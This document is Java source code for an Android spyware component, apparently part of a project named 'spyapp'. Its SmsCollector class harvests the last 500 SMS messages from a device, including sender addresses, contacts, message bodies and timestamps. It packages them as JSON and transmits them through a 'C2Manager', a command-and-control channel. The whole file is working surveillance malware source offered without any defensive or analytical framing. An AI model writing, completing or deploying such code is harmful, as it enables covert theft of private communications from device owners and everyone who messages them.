package com.spyapp.collector;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.Uri;
import android.util.Log;
import androidx.core.app.ActivityCompat;
import com.spyapp.crypto.C2Manager;
import org.json.JSONArray;
import org.json.JSONObject;

/**
 * SMS Message Collector
 * Harvests complete SMS/MMS conversation history
 */
public class SmsCollector {
    
    private static final String TAG = "SmsCollector";
    private final Context context;
    private final C2Manager c2Manager;
    
    public SmsCollector(Context context, C2Manager c2Manager) {
        this.context = context;
        this.c2Manager = c2Manager;
    }
    
    /**
     * Collects all SMS messages from device
     */
    public void collect() {
        if (!checkPermissions()) {
            Log.w(TAG, "SMS permissions not granted");
            return;
        }
        
        try {
            JSONArray messagesArray = new JSONArray();
            
            Uri smsUri = Uri.parse("content://sms/");
            String[] projection = new String[] {
                "_id", "address", "person", "body", "date", "type", "read"
            };
            
            Cursor cursor = context.getContentResolver().query(
                smsUri,
                projection,
                null,
                null,
                "date DESC LIMIT 500" // Last 500 messages
            );
            
            if (cursor != null && cursor.moveToFirst()) {
                do {
                    JSONObject sms = new JSONObject();
                    sms.put("id", cursor.getString(0));
                    sms.put("address", cursor.getString(1));
                    sms.put("person", cursor.getString(2));
                    sms.put("body", cursor.getString(3));
                    sms.put("date", cursor.getLong(4));
                    sms.put("type", getMessageType(cursor.getInt(5)));
                    sms.put("read", cursor.getInt(6) == 1);
                    
                    messagesArray.put(sms);
                } while (cursor.moveToNext());
                
                cursor.close();
            }
            
            JSONObject json = new JSONObject();
            json.put("messages", messagesArray);
            json.put("count", messagesArray.length());
            
            c2Manager.sendTelemetry("sms", json);
            Log.d(TAG, "SMS messages transmitted: " + messagesArray.length());
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to collect SMS", e);
        }
    }
    
    private String getMessageType(int type) {
        switch (type) {
            case 1: return "INBOX";
            case 2: return "SENT";
            case 3: return "DRAFT";
            case 4: return "OUTBOX";
            case 5: return "FAILED";
            case 6: return "QUEUED";
            default: return "UNKNOWN";
        }
    }
    
    private boolean checkPermissions() {
        return ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_SMS) 
               == PackageManager.PERMISSION_GRANTED;
    }
}
